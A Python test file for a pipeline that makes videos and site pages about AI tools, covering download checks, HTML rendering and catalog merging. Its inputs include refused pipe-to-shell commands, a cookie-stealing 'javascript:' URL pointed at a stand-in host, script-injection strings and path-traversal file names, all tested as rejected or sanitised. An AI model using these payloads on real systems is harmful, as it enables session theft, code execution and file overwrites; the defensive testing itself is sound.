    assert deliverable.build_pdf(s, {"what": "w", "steps": ["s"], "uses": [], "skip_if": ""},
                                 str(tmp_path / "m.pdf"))
    assert any("179,314 stars" in str(t) for t in drawn), \
        "meta_line built but never drawn (the a25ae56 regression)"


# ------------------------------------------------- v3-E.2: receipts (docs/spec/ai-pulse-v3e2.md)
def test_check_plan_downloads_and_never_executes():
    """The security line: a pip sdist download runs setup.py, a wheel download runs
    nothing — so pip is pinned to wheels; clone is shallow; a piped-sh, docker or
    URL-install segment (all of which would execute candidate code, or measure a
    10KB script and call it 'the download') is refused. Pure — no network."""
    from factverse import receipts as rc
    p = rc.check_plan("pip install unsloth", "D")
    assert p["kind"] == "pip" and p["target"] == "unsloth" and p["dest"] == "D"
    assert p["args"][0] == sys.executable and p["args"][-1] == "D"
    assert p["args"][1:4] == ["-m", "pip", "download"], \
        "the verb IS the security invariant — install would execute"
    i = p["args"].index("--only-binary")
    assert p["args"][i + 1] == ":all:" and "--no-deps" in p["args"]
    assert "--no-cache-dir" in p["args"], "a cached wheel is a 0.1s 'download' — a lie"

    # extras, pins and flags reduce to the bare name
    p = rc.check_plan("pip install -U 'transformers[torch]>=4.44'", "D")
    assert p["target"] == "transformers"

    # a URL install is a source build = execution; refuse, do not "fail later".
    # So is a local directory ('.'), and a consuming flag's argument is not a
    # package (pip download requirements.txt would fetch a PyPI squatter's wheel).
    assert rc.check_plan("pip install git+https://github.com/o/r", "D") is None
    assert rc.check_plan("pip install .", "D") is None
    assert rc.check_plan("pip install -e .", "D") is None
    assert rc.check_plan("pip install -r requirements.txt", "D") is None

    p = rc.check_plan("git clone https://github.com/ollama/ollama", "D")
    assert p["kind"] == "clone" and p["args"] == \
        ["git", "clone", "--depth", "1", "https://github.com/ollama/ollama", "D"]

    p = rc.check_plan("curl -LO https://example.com/model.gguf", "D")
    assert p["kind"] == "fetch" and p["target"] == "https://example.com/model.gguf" \
        and p["args"] == []

    # the first CHECKABLE segment wins, non-matching segments are skipped
    p = rc.check_plan("cd app • pip install foo • git clone https://x.com/y", "D")
    assert p["kind"] == "pip" and p["target"] == "foo"

    for refused in ("curl -fsSL https://ollama.com/install.sh | sh",
                    "docker run -it ubuntu", "npx create-thing",
                    "bash <(curl https://x.sh)", "just words no commands",
                    # the review caught the non-piped shell forms slipping through:
                    "curl https://x.sh -o i.sh && sh i.sh",
                    "wget https://x.sh; bash x.sh",
                    'bash -c "$(curl -fsSL https://x.sh)"',
                    "sh -c `curl https://x.sh`"):
        assert rc.check_plan(refused, "D") is None, refused


def test_run_check_fails_soft_at_every_seam(monkeypatch, tmp_path):
    """The unattended-run law: timeout, nonzero exit, empty destination and a dead
    network each return None — never a raise, and the destination never survives."""
    from factverse import receipts as rc
    plan = rc.check_plan("pip install foo", str(tmp_path / "dl"))

    class _R:
        returncode = 1
        stdout = stderr = ""
    monkeypatch.setattr(rc.subprocess, "run", lambda *a, **k: _R())
    assert rc.run_check(plan) is None

    def boom(*a, **k):
        raise rc.subprocess.TimeoutExpired(cmd="pip", timeout=180)
    monkeypatch.setattr(rc.subprocess, "run", boom)
    assert rc.run_check(plan) is None

    class _OK:
        returncode = 0
        stdout = "Collecting foo"
        stderr = ""
    monkeypatch.setattr(rc.subprocess, "run", lambda *a, **k: _OK())  # empty dest
    assert rc.run_check(plan) is None
    assert not (tmp_path / "dl").exists(), "destination must be cleaned up on failure too"

    import requests as _requests
    monkeypatch.setattr(_requests, "get",
                        lambda *a, **k: (_ for _ in ()).throw(RuntimeError("net down")))
    fplan = rc.check_plan("curl -LO https://example.com/m.gguf", str(tmp_path / "dl"))
    assert rc.run_check(fplan) is None
    assert rc.run_check(None) is None

    # the review's high finding: requests' timeout bounds the gap BETWEEN reads,
    # not the total — an endless stream must trip the byte cap / wall clock, not
    # hold the unattended run until the 90-minute CI job kill
    class _Stream:
        status_code = 200
        def __enter__(self):
            return self
        def __exit__(self, *a):
            return False
        def iter_content(self, n):
            while True:
                yield b"x" * 1024
    monkeypatch.setattr(_requests, "get", lambda *a, **k: _Stream())
    monkeypatch.setattr(rc, "FETCH_MAX_BYTES", 4096)
    assert rc.run_check(fplan) is None
    assert not (tmp_path / "dl").exists()


def test_run_check_measures_the_real_download(monkeypatch, tmp_path):
    """Seconds and megabytes come from the measured download, the output lines are
    the footage, and the destination (GBs for a torch wheel) is removed after."""
    from factverse import receipts as rc
    dest = tmp_path / "dl"
    plan = rc.check_plan("pip install foo", str(dest))

    class _OK:
        returncode = 0
        stdout = "Collecting foo\nDownloading foo-1.0-py3-none-any.whl (15.5 MB)\nSaved foo.whl"
        stderr = ""

    def fake_run(args, **kw):
        d = Path(args[-1])
        d.mkdir(parents=True, exist_ok=True)
        with open(d / "foo.whl", "wb") as f:
            f.seek(15_500_000 - 1)
            f.write(b"x")
        return _OK()
    monkeypatch.setattr(rc.subprocess, "run", fake_run)
    monkeypatch.setattr(rc, "_pypi_info", lambda p: {"version": "1.0", "released": "2026-08-01"})
    r = rc.run_check(plan)
    assert r["kind"] == "pip" and r["target"] == "foo"
    assert r["mb"] == 16 and isinstance(r["seconds"], float)
    assert r["lines"][0] == "Collecting foo" and len(r["lines"]) <= 8
    assert r["version"] == "1.0" and len(r["date"]) == 10
    assert not dest.exists(), "a torch-sized wheel must not be left on the runner"
    # the rounding contract: 1 decimal under 10 MB, whole numbers from 10 up —
    # and a real download is never spoken as "0 megabytes"
    assert rc._round_mb(9_440_000) == 9.4 and rc._round_mb(15_500_000) == 16
    assert rc._round_mb(40_000) == 0.1 and rc._round_mb(0) == 0


def test_footage_lines_show_the_tool_not_the_runner():
    """Live-inspection amendments (spec v3-E.2): the first real frames carried pip's
    [notice] upgrade nags and the machine's own temp path in the 'Saved' line —
    runner housekeeping burned onto a to-be-published video."""
    from factverse import receipts as rc
    raw = ("Collecting openai\n"
           "Saved d:\\temp\\factverse\\temp\\receipts_dl\\openai-3.3.1-py3-none-any.whl\n"
           "Successfully downloaded openai\n"
           "[notice] A new release of pip is available: 24.0 -> 26.2.1\n"
           "[notice] To update, run: python.exe -m pip install --upgrade pip\n")
    lines = rc._clean_lines(raw)
    assert lines == ["Collecting openai", "Saved openai-3.3.1-py3-none-any.whl",
                     "Successfully downloaded openai"]
    assert rc._clean_lines("\n".join(f"line {i}" for i in range(20)))[-1] == "line 7"
    # ...on BOTH separators (pathlib's .name is a no-op for backslashes on posix —
    # the exact bug that turned this test red on ubuntu CI), and for the clone
    # branch's own path leak, git's "Cloning into '<abs path>'..." stderr line
    assert rc._basename("/home/runner/work/repo/x.whl") == "x.whl"
    assert rc._basename("d:\\temp\\dl\\x.whl") == "x.whl"
    posix = rc._clean_lines("Saved /home/runner/work/FactVerse/temp/receipts_dl/x.whl\n"
                            "Cloning into '/home/runner/work/FactVerse/temp/receipts_dl'...\n")
    assert posix == ["Saved x.whl", "Cloning into 'receipts_dl'..."]


def test_beat_lands_on_the_install_scene_and_nowhere_else():
    """spec v3-E.2 #8/#9: the beat is appended to the SAME scene inject_code_card
    targets (first INSTALL_KW scene, never hook, never finale); a script with no
    install scene gets no beat at all; the result survives rewrites via _CARRY."""
    from factverse import receipts as rc
    res = {"kind": "pip", "target": "foo", "seconds": 18.4, "mb": 247,
           "lines": [], "date": "2026-08-24"}
    s = {"scenes": [{"narration": "Hook - the promise."},
                    {"narration": "Install it with pip install foo."},
                    {"narration": "Now build things."},
                    {"narration": "The exact command is in the description."}]}
    assert rc.install_scene_idx(s) == 1
    assert rc.add_beat(s, res)
    beat = rc.beat_text(res)
    assert s["scenes"][1]["narration"].endswith(beat)
    assert beat == (f"Checked by {ap.fv.CHANNEL_NAME} on August 24: the download "
                    f"finished in 18.4 seconds at 247 megabytes.")
    assert "megabytes" in beat and "MB" not in beat, "TTS reads units as words"
    assert s["scenes"][0]["narration"] == "Hook - the promise."
    assert s["receipts"] is res
    assert "receipts" in ap._CARRY, \
        "a script-level key not in _CARRY is DROPPED by every rewrite pass (the documented trap)"

    bare = {"scenes": [{"narration": "Hook."}, {"narration": "Just talk."},
                       {"narration": "Bye."}]}
    assert rc.install_scene_idx(bare) is None
    assert not rc.add_beat(bare, res)
    assert "receipts" not in bare and bare["scenes"][1]["narration"] == "Just talk."


def test_beat_numbers_support_the_packaging():
    """spec v3-E.2 #7: the beat lands before packaging_payoff reads the narration,
    so a thumb number spoken only in the beat is a KEPT promise, not a stripped one."""
    from factverse import gates
    from factverse import receipts as rc
    res = {"kind": "pip", "target": "foo", "seconds": 12, "mb": 247,
           "lines": [], "date": "2026-08-24"}
    s = {"title": "How to run Foo locally", "thumb_text": "247 MB",
         "format": "tool", "verified_facts": {},
         "scenes": [{"narration": "Hook."},
                    {"narration": "Install it with pip install foo."},
                    {"narration": "Outro."}]}
    stripped = gates.packaging_payoff(dict(s, scenes=[dict(x) for x in s["scenes"]]))
    assert not stripped["ok"], "sanity: without the beat, 247 is an unkept promise"
    assert rc.add_beat(s, res)
    kept = gates.packaging_payoff(s)
    assert kept["ok"] and s["thumb_text"] == "247 MB"


def test_receipt_clip_replaces_the_card_and_renders_to_its_exact_slot(monkeypatch):
    """The C.3 law: a scene's time splits equally between its clips, so the animated
    clip must be rendered to the share step5_build will actually give it — replacing
    a leading stat/code card keeps the denominator, joining raises it by one."""
    from factverse import receipts as rc
    asked = []
    monkeypatch.setattr(rc, "make_terminal_clip",
                        lambda res, out, seconds: asked.append(round(seconds, 3)) or "R.mp4")
    s = {"receipts": {"kind": "pip", "target": "foo", "seconds": 1, "mb": 1,
                      "lines": [], "date": "2026-08-24"},
         "scenes": [{"narration": "Hook."},
                    {"narration": "Install it with pip install foo."},
                    {"narration": "Outro."}]}
    clips = [["shot0.mp4"], ["statcard_02.mp4", "shot1.mp4"], ["shot2.mp4"]]
    assert rc.inject_receipt_clip(s, clips, [4.0, 8.0, 4.0]) == 1
    assert clips[1] == ["R.mp4", "shot1.mp4"] and asked[-1] == 4.0  # replaced: 8/2

    clips = [["shot0.mp4"], ["codecard.mp4", "shot1.mp4"], ["shot2.mp4"]]
    assert rc.inject_receipt_clip(s, clips, [4.0, 8.0, 4.0]) == 1
    assert clips[1][0] == "R.mp4" and len(clips[1]) == 2 and asked[-1] == 4.0

    clips = [["shot0.mp4"], ["shot1.mp4"], ["shot2.mp4"]]
    assert rc.inject_receipt_clip(s, clips, [4.0, 8.0, 4.0]) == 1
    assert clips[1] == ["R.mp4", "shot1.mp4"] and asked[-1] == 4.0  # joined: 8/(1+1)

    assert rc.inject_receipt_clip({"scenes": s["scenes"]}, clips, [4, 8, 4]) == 0
    assert rc.inject_receipt_clip(s, [], [4, 8, 4]) == 0
    assert rc.inject_receipt_clip(s, clips, None) == 0, "no timings -> no clip, never a guess"


def test_terminal_clip_frames_are_real_and_reveal_the_summary(monkeypatch, tmp_path):
    """The frames are rendered (1280x720, FPS 30, brand baseline) and the summary
    line actually ARRIVES at 70% — a reveal that never fires would show a receipt
    with no verdict. ffmpeg itself is stubbed (tests never run it)."""
    from PIL import Image
    from factverse import receipts as rc
    seen = {}

    def fake_ffmpeg(args, timeout=300):
        fdir = Path([a for a in args if a.endswith("%04d.png")][0]).parent
        frames = sorted(fdir.glob("*.png"))
        seen["n"] = len(frames)
        seen["fps"] = args[args.index("-framerate") + 1]
        first, last = Image.open(frames[0]), Image.open(frames[-1])
        seen["size"] = first.size
        seen["baseline"] = last.getpixel((640, 716))
        g = (63, 185, 80)
        count = lambda im: next((n for n, c in (im.getcolors(1 << 20) or []) if c == g), 0)
        seen["green_grew"] = count(last) > count(first)
        with open(args[-1], "wb") as f:
            f.write(b"\0" * 25000)
        return True
    monkeypatch.setattr(rc, "_ffmpeg", fake_ffmpeg)
    res = {"kind": "pip", "target": "foo", "seconds": 3.2, "mb": 12,
           "lines": ["Collecting foo", "Saved foo-1.0-py3-none-any.whl"],
           "date": "2026-08-24"}
    out = rc.make_terminal_clip(res, str(tmp_path / "receipt.mp4"), 0.2)
    assert out and seen["n"] == 6 and seen["fps"] == "30"
    assert seen["size"] == (1280, 720) and seen["baseline"] == (220, 38, 38)
    assert seen["green_grew"], "the summary line never arrived on the held frame"
    # frame count CEILS: a clip even 1/30s short of its share is looped by
    # step5_build and the wrapped first frame flashes at the scene cut
    rc.make_terminal_clip(res, str(tmp_path / "z.mp4"), 0.21)
    assert seen["n"] == 7
    assert rc.make_terminal_clip(res, str(tmp_path / "x.mp4"), 0) is None
    assert rc.make_terminal_clip({}, str(tmp_path / "y.mp4"), 3) is None


# =============================================================== v3-F.1: the site
import pytest

from factverse import site
from factverse import state_merge as sm


def _entry(page="2026-08-31-a.html", **over):
    e = {"page": page, "pdf": page[:-5] + ".pdf", "title": "A Tool", "slug": "a",
         "date": "2026-08-31", "tool": "x/y", "command": "pip install x",
         "source_url": "https://github.com/x/y",
         "video_url": "https://youtube.com/watch?v=ABCDEFGHIJK",
         "video_id": "ABCDEFGHIJK", "what": "It does a thing.",
         "uses": ["one", "two", "three"], "skip_if": "You use Windows."}
    e.update(over)
    return e


def test_page_name_shares_the_pdf_stem():
    """v3-F.1 #6: one slug, two files. A second naming rule would drift and 404."""
    assert site.page_name("2026-08-31-hello.pdf") == "2026-08-31-hello.html"
    assert site.page_name("2026-08-31-hello.PDF") == "2026-08-31-hello.html"
    assert site.page_name("") == ""
    assert site.page_name(None) == ""


def test_video_id_survives_every_url_form():
    for u in ("https://youtube.com/watch?v=ABCDEFGHIJK",
              "https://youtu.be/ABCDEFGHIJK",
              "https://www.youtube-nocookie.com/embed/ABCDEFGHIJK",
              "https://youtube.com/shorts/ABCDEFGHIJK"):
        assert site.video_id(u) == "ABCDEFGHIJK", u
    assert site.video_id("") == "" and site.video_id(None) == ""
    assert site.video_id("https://example.com/watch?v=short") == ""


def test_render_page_carries_every_locked_section(monkeypatch):
    """v3-F.1 #7/#9/#10 - the sections, the copy button and the share card."""
    monkeypatch.setattr(site.fv, "setting", _settings(deliverable_base_url="https://x.test"))
    h = site.render_page(_entry())
    assert "<h1>A Tool</h1>" in h
    assert 'id="cmd">pip install x<' in h and 'id="c"' in h        # command + Copy button
    assert "It does a thing." in h
    for u in ("one", "two", "three"):
        assert "<li>" + u + "</li>" in h
    assert "You use Windows." in h
    assert "youtube-nocookie.com/embed/ABCDEFGHIJK" in h           # #7 embed
    assert 'href="2026-08-31-a.pdf"' in h                          # PDF download, same dir
    assert "https://github.com/x/y" in h
    # #10: the card F.2/F.3 will rely on
    assert ('property="og:image" content='
            '"https://i.ytimg.com/vi/ABCDEFGHIJK/maxresdefault.jpg"') in h
    assert 'rel="canonical" href="https://x.test/tools/2026-08-31-a.html"' in h
    assert 'name="twitter:card" content="summary_large_image"' in h
    # no network dependencies (#9): no CDN, no font host, no analytics
    for bad in ("cdn.", "fonts.googleapis", "google-analytics", "gtag"):
        assert bad not in h


def test_render_page_escapes_everything_it_interpolates():
    """A repo title or README-derived command is untrusted text. It is HTML-escaped
    everywhere, including in the copy button's source - the command lives in the DOM
    as text, never as a JS string literal."""
    h = site.render_page(_entry(title="<script>alert(1)</script>",
                                command='echo "<b>&</b>"',
                                what="a & b", source_url="https://x/?a=1&b=2"))
    assert "<script>alert(1)</script>" not in h
    assert "&lt;script&gt;alert(1)&lt;/script&gt;" in h
    assert "&lt;b&gt;&amp;&lt;/b&gt;" in h
    assert h.count("<script>") == 1                    # only our own copy handler


def test_render_page_degrades_when_fields_are_missing():
    """A run with no upload, no PDF and a failed extraction still gets a page."""
    h = site.render_page({"page": "p.html", "title": "T", "date": "2026-08-31"})
    assert "<h1>T</h1>" in h
    for absent in ("<iframe", "og:image", "Download the 1-page PDF", 'id="cmd"'):
        assert absent not in h
    assert site.render_page({}).startswith("<!doctype html>")
    assert site.render_page(None).startswith("<!doctype html>")


def test_index_is_newest_first_and_survives_an_empty_catalog(monkeypatch):
    monkeypatch.setattr(site.fv, "setting", _settings())
    rows = [_entry("2026-08-29-a.html", date="2026-08-29", title="Older"),
            _entry("2026-08-31-b.html", date="2026-08-31", title="Newer")]
    h = site.render_index(rows)
    assert h.index("Newer") < h.index("Older")          # #11 newest first
    assert 'href="tools/2026-08-31-b.html"' in h
    assert "2 tools" in h
    empty = site.render_index([])
    assert "The first tool page lands here" in empty and "<h1>" in empty


def test_rebuild_is_deterministic_and_only_writes_on_change(monkeypatch, tmp_path):
    """Acceptance #2: same catalog in, byte-identical files out - so CI can rebuild
    the site after state_merge instead of stashing HTML the way it stashes PDFs."""
    monkeypatch.setattr(site.fv, "setting", _settings())
    monkeypatch.setattr(site, "DOCS", tmp_path)
    monkeypatch.setattr(site, "TOOLS_DIR", tmp_path / "tools")
    rows = [_entry("2026-08-2%d-t.html" % i, date="2026-08-2%d" % i) for i in (1, 2, 3)]
    assert site.rebuild(rows) == 5                       # 3 pages + index + sitemap
    before = {p.name: p.read_bytes() for p in tmp_path.rglob("*") if p.is_file()}
    assert len(before) == 5 and "index.html" in before and "sitemap.xml" in before
    assert site.rebuild(rows) == 0                       # nothing changed -> git stays clean
    after = {p.name: p.read_bytes() for p in tmp_path.rglob("*") if p.is_file()}
    assert before == after
    xml = (tmp_path / "sitemap.xml").read_text(encoding="utf-8")
    assert xml.count("<url>") == 4 and "2026-08-23-t.html" in xml


def test_rebuild_caps_the_pages_it_rewrites(monkeypatch, tmp_path):
    """The catalog grows forever; regeneration must not. Older pages stay on disk."""
    monkeypatch.setattr(site.fv, "setting", _settings())
    monkeypatch.setattr(site, "DOCS", tmp_path)
    monkeypatch.setattr(site, "TOOLS_DIR", tmp_path / "tools")
    monkeypatch.setattr(site, "MAX_PAGES", 2)
    rows = [_entry("2026-08-1%d-t.html" % i, date="2026-08-1%d" % i) for i in (1, 2, 3)]
    site.rebuild(rows)
    assert sorted(p.name for p in (tmp_path / "tools").iterdir()) == \
        ["2026-08-12-t.html", "2026-08-13-t.html"]
    assert "2026-08-11-t.html" in (tmp_path / "index.html").read_text(encoding="utf-8")


def test_every_site_seam_fails_soft(monkeypatch, tmp_path):
    """#12: this runs between yt_upload and record_run. A raise here publishes a
    SECOND video into the same slot, so no path may raise - ever."""
    boom = lambda *a, **k: (_ for _ in ()).throw(RuntimeError("boom"))
    with pytest.MonkeyPatch.context() as mp:
        mp.setattr(site.fv, "setting", _settings())
        mp.setattr(site, "DOCS", tmp_path)
        mp.setattr(site, "TOOLS_DIR", tmp_path / "tools")
        mp.setattr(site, "render_page", boom)
        # one unrenderable row is SKIPPED, and the index + sitemap below it are still
        # written: aborting the loop froze the whole site at its last good state
        # forever, while publish_page still returned a URL and the ledger still said
        # tool_page=True. Nothing about that was visible in the log.
        assert site.rebuild([_entry()]) == 2
        assert (tmp_path / "index.html").exists() and (tmp_path / "sitemap.xml").exists()
    with pytest.MonkeyPatch.context() as mp:
        mp.setattr(site.fv, "setting", _settings())
        mp.setattr(site, "DOCS", tmp_path)
        mp.setattr(site, "TOOLS_DIR", tmp_path / "tools")
        mp.setattr(site, "render_index", boom)         # outside the loop -> -1, no raise
        assert site.rebuild([_entry()]) == -1
    with pytest.MonkeyPatch.context() as mp:
        mp.setattr(site.fv, "setting", _settings())
        mp.setattr(site, "CATALOG", tmp_path / "cat.json")
        mp.setattr(site, "entry_for", boom)
        assert site.publish_page({"cheat_sheet": "a.pdf"}, {}, "u") is None
    # an unwritable catalog is reported, not raised
    with pytest.MonkeyPatch.context() as mp:
        mp.setattr(site.fv, "setting", _settings())
        mp.setattr(site, "CATALOG", tmp_path / "cat.json")
        mp.setattr(site, "save_catalog", boom)
        assert site.publish_page(_entry(), {}, "u") is None
    # a corrupt or missing catalog reads as empty, never as a crash
    bad = tmp_path / "bad.json"
    bad.write_text("{not json", encoding="utf-8")
    assert site.load_catalog(bad) == []
    assert site.load_catalog(tmp_path / "nope.json") == []
    bad.write_text('{"page": "x"}', encoding="utf-8")     # a dict, not a list
    assert site.load_catalog(bad) == []


def test_kill_switch_stops_the_page(monkeypatch, tmp_path):
    monkeypatch.setattr(site, "CATALOG", tmp_path / "cat.json")
    monkeypatch.setattr(site.fv, "setting", _settings(site_pages=False))
    assert site.publish_page(_tool_script(5), {}, "https://youtu.be/ABCDEFGHIJK") is None
    assert not (tmp_path / "cat.json").exists()


def test_entry_and_upsert_replace_rather_than_stack(monkeypatch):
    monkeypatch.setattr(site.fv, "setting", _settings())
    s = dict(_tool_script(5), cheat_sheet="2026-08-31-t.pdf", signal_title="x/y")
    e = site.entry_for(s, {"what": "w", "uses": "a\nb\nc\nd", "skip_if": "s"},
                       "https://youtu.be/ABCDEFGHIJK")
    assert e["page"] == "2026-08-31-t.html" and e["pdf"] == "2026-08-31-t.pdf"
    assert e["command"] == "pip install x" and e["video_id"] == "ABCDEFGHIJK"
    assert e["uses"] == ["a", "b", "c"]           # a string answer is coerced, then capped
    assert e["tool"] == "x/y"
    rows = site.upsert([e], dict(e, title="Corrected"))
    assert len(rows) == 1 and rows[0]["title"] == "Corrected"


def test_catalog_merge_keeps_one_row_per_page():
    """The generic list union dedups on exact equality, so a retry with a new
    video_url would print the same tool twice on the index."""
    assert "state/tools_index.json" in sm.FILES
    ours = json.dumps([_entry(video_url="https://youtu.be/NEWNEWNEW1", title="Ours")])
    theirs = json.dumps([_entry(video_url=""),
                         _entry("2026-08-30-b.html", date="2026-08-30")])
    merged = json.loads(sm.merge_file("state/tools_index.json", ours, theirs))
    assert len(merged) == 2
    row = next(r for r in merged if r["page"] == "2026-08-31-a.html")
    assert row["title"] == "Ours" and row["video_url"] == "https://youtu.be/NEWNEWNEW1"
    # a later date wins over an earlier one regardless of side
    late = json.dumps([_entry(date="2026-09-02", title="Later")])
    m2 = json.loads(sm.merge_file("state/tools_index.json", theirs, late))
    assert next(r for r in m2 if r["page"] == "2026-08-31-a.html")["title"] == "Later"
    # junk rows never reach the renderer
    m3 = json.loads(sm.merge_file("state/tools_index.json",
                                  json.dumps(["x", {}, None]), theirs))
    assert all(isinstance(r, dict) and r.get("page") for r in m3)


def test_ci_stashes_and_rebuilds_the_site():
    """The tracked-state trap: a file the run writes must be in BOTH the stash list
    and state_merge.FILES, or `checkout -B main origin/main` reverts it silently."""
    wf = (Path(__file__).resolve().parents[1] / ".github/workflows/publish.yml").read_text(
        encoding="utf-8")
    assert "state/tools_index.json" in wf
    # the rebuild must run AFTER the merge (the merged catalog is the source of truth)
    # and BEFORE the add, or the regenerated HTML is never committed
    merge_at = wf.index("python -m factverse.state_merge")
    build_at = wf.index("python -m factverse.site")
    add_at = wf.index("git add docs/index.html")
    assert merge_at < build_at < add_at
    assert "git add docs/tools" in wf and "docs/sitemap.xml" in wf


def test_planted_cheat_sheet_name_cannot_escape_or_ship(monkeypatch, tmp_path):
    """The _CARRY trap in a new place. `cheat_sheet` is in _CARRY and
    `_validate_script` mutates the LLM's dict IN PLACE, so a model-planted key
    SURVIVES. Measured before the fix: the planted name was stamped into the
    published description AND joined onto TOOLS_DIR, so '../../../x.pdf' wrote an
    HTML page outside docs/ while _write reported success.

    Two defences, both pinned here: run() pops the key (it computes it itself, the
    way it pops `receipts`), and safe_name() refuses a path either way.
    """
    # 1. the name is basenamed on BOTH separators, then charset-filtered
    assert dlv.safe_name("../../../PLANTED.pdf") == "PLANTED.pdf"
    assert dlv.safe_name(r"..\..\windows\PLANTED.pdf") == "PLANTED.pdf"
    assert dlv.safe_name("/etc/passwd") == "passwd"
    assert dlv.safe_name("a b;rm -rf.pdf") == "a-b-rm--rf.pdf"
    assert dlv.safe_name("...") == "" and dlv.safe_name("") == "" and dlv.safe_name(None) == ""
    assert len(dlv.safe_name("x" * 400)) == 120

    # 2. a planted page name never becomes a path when the site is rebuilt
    monkeypatch.setattr(site.fv, "setting", _settings())
    monkeypatch.setattr(site, "DOCS", tmp_path)
    monkeypatch.setattr(site, "TOOLS_DIR", tmp_path / "tools")
    site.rebuild([_entry(page="../../../ESCAPED.html"), _entry(page="../evil"), _entry()])
    written = sorted(p.name for p in tmp_path.rglob("*.html"))
    assert written == ["2026-08-31-a.html", "ESCAPED.html", "index.html"]
    assert not list(tmp_path.parent.glob("ESCAPED.html"))     # nothing above the root
    assert not list(tmp_path.glob("evil"))                    # not even an extensionless one


def test_run_pops_a_planted_cheat_sheet_before_it_is_published():
    """The description link is a permanent artifact of a live video: it must be the
    name run() derives from the title, never one the model handed us."""
    src = (Path(ap.__file__)).read_text(encoding="utf-8")
    i_pop = src.index('script.pop("cheat_sheet", None)')
    i_place = src.index("def place_description_blocks")
    i_recpop = src.index('script.pop("receipts", None)')
    assert abs(i_pop - i_recpop) < 800          # popped beside receipts, same reason
    # and the value the description ends up with is derived, not carried
    s = ap._validate_script(
        {"title": "Real Title", "description": "hook.\n\nbody", "tags": [],
         "cheat_sheet": "../../../PLANTED.pdf",
         "scenes": [{"narration": "w " * 40, "visual_query": "v"} for _ in range(6)]},
        "Real Title", "https://github.com/x/y")
    s.pop("cheat_sheet", None)                  # what run() does at that line
    s["format"] = "tool"
    s["deliverable"] = {"kind": "command", "text": "pip install x", "url": "https://x/y"}
    ap.place_description_blocks(s)
    assert "PLANTED" not in s["description"]
    assert s["cheat_sheet"].endswith("-real-title.pdf")


# ---- v3-F.1 review pass: 9 reproduced defects, one test each ----------------
def test_a_name_planted_in_a_LATER_rewrite_pass_dies_too():
    """The first fix popped `cheat_sheet` once in run() — but critique_pass,
    enforce_length and enforce_max_length all run AFTER that pop, and _carry_over
    only restores a key it finds in the source. A name planted in the critique
    answer therefore survived, and place_description_blocks ('and not
    script.get("cheat_sheet")') declined to overwrite it: the live video shipped
    '.../tools/' with no file name at all when safe_name reduced it to ''.

    The pop belongs INSIDE _validate_script, which every pass runs before
    _carry_over hands the legitimate value back."""
    planted = {"title": "T", "description": "hook.\n\nbody", "tags": [],
               "cheat_sheet": "...", "receipts": {"kind": "pip", "mb": 999},
               "scenes": [{"narration": "w " * 40, "visual_query": "v"} for _ in range(6)]}
    v = ap._validate_script(dict(planted), "T", "https://github.com/x/y")
    assert "cheat_sheet" not in v and "receipts" not in v      # both plants dropped

    # ...and the real one still survives the pass, because _carry_over restores it
    real = dict(v, cheat_sheet="2026-08-31-real.pdf", receipts={"kind": "pip", "mb": 1})
    carried = ap._carry_over(real, ap._validate_script(dict(planted), "T", ""))
    assert carried["cheat_sheet"] == "2026-08-31-real.pdf"
    assert carried["receipts"]["mb"] == 1


def test_the_page_never_offers_a_pdf_that_was_not_written(monkeypatch, tmp_path):
    """make_cheat_sheet is fail-soft (None on a reportlab failure or a <1KB file).
    run() has that answer; entry_for used to ignore it and render the download
    button anyway, so the page shipped a 404 on exactly the day the PDF seam failed."""
    monkeypatch.setattr(site.fv, "setting", _settings())
    s = dict(_tool_script(5), cheat_sheet="2026-08-31-t.pdf", title="T")
    wrote = site.entry_for(s, {}, "", pdf="2026-08-31-t.pdf")
    failed = site.entry_for(s, {}, "", pdf=None if False else "")   # make_cheat_sheet -> None
    assert wrote["pdf"] == "2026-08-31-t.pdf" and failed["pdf"] == ""
    assert "Download the 1-page PDF" in site.render_page(wrote)
    assert "Download the 1-page PDF" not in site.render_page(failed)
    # the page itself is still written — only the button is gone
    assert failed["page"] == "2026-08-31-t.html"


def test_pdf_href_and_the_written_file_are_the_same_name(monkeypatch):
    """entry_for sanitized `page` but stored `pdf` raw, so the moment safe_name
    changed anything the button pointed somewhere the PDF was never written."""
    monkeypatch.setattr(site.fv, "setting", _settings())
    e = site.entry_for({"title": "T", "cheat_sheet": "../../../../CNAME.pdf"}, {}, "",
                       pdf="../../../../CNAME.pdf")
    assert e["pdf"] == "CNAME.pdf" == dlv.safe_name("../../../../CNAME.pdf")
    h = site.render_page(e)
    assert 'href="CNAME.pdf"' in h
    assert "../../" not in h          # only the brand's own ../index.html may be relative
    assert h.count("../") == 1
    # and a long name keeps the extension it is looked up by
    long_pdf = dlv.safe_name("2026-08-31-" + "x" * 300 + ".pdf")
    assert long_pdf.endswith(".pdf") and len(long_pdf) <= 120
    assert site.page_name(long_pdf).endswith(".html")


def test_a_non_http_source_url_is_never_linked(monkeypatch):
    """deliverable.url is written by a model grounded in a third-party README, and
    the page is served from our own Pages origin. html.escape cannot help: a scheme
    is not a metacharacter. screencap.py already refuses this same field."""
    monkeypatch.setattr(site.fv, "setting", _settings())
    for bad in ("javascript:fetch('https://evil.test/'+document.cookie)",
                "data:text/html;base64,PHNjcmlwdD4=", "vbscript:x", "  JavaScript:alert(1)"):
        e = site.entry_for({"title": "T", "cheat_sheet": "a.pdf",
                            "deliverable": {"text": "pip install x", "url": bad}}, {}, "")
        assert e["source_url"] == "", bad
        assert "javascript" not in site.render_page(e).lower()
        assert "data:text/html" not in site.render_page(e)
    ok = site.entry_for({"title": "T", "cheat_sheet": "a.pdf",
                         "deliverable": {"text": "x", "url": "https://github.com/x/y"}}, {}, "")
    assert ok["source_url"] == "https://github.com/x/y"


def test_every_url_surface_uses_the_same_sanitized_name(monkeypatch, tmp_path):
    """rebuild() sanitized only the FILE it wrote; the canonical, the index href and
    the sitemap <loc> interpolated the raw `page` — so they could advertise a URL the
    generator had deliberately refused to create. The catalog is merged state read
    back off origin/main, so it is the input trusted least."""
    monkeypatch.setattr(site.fv, "setting", _settings(deliverable_base_url="https://x.test"))
    monkeypatch.setattr(site, "DOCS", tmp_path)
    monkeypatch.setattr(site, "TOOLS_DIR", tmp_path / "tools")
    hostile = [_entry(page="../../../pwned.html"), _entry(page='q".html'),
               _entry(page="no-extension"), _entry()]
    site.rebuild(hostile)
    on_disk = sorted(p.name for p in (tmp_path / "tools").iterdir())
    index = (tmp_path / "index.html").read_text(encoding="utf-8")
    smap = (tmp_path / "sitemap.xml").read_text(encoding="utf-8")
    assert on_disk == ["2026-08-31-a.html", "pwned.html", "q-.html"]
    for name in on_disk:
        assert f'href="tools/{name}"' in index
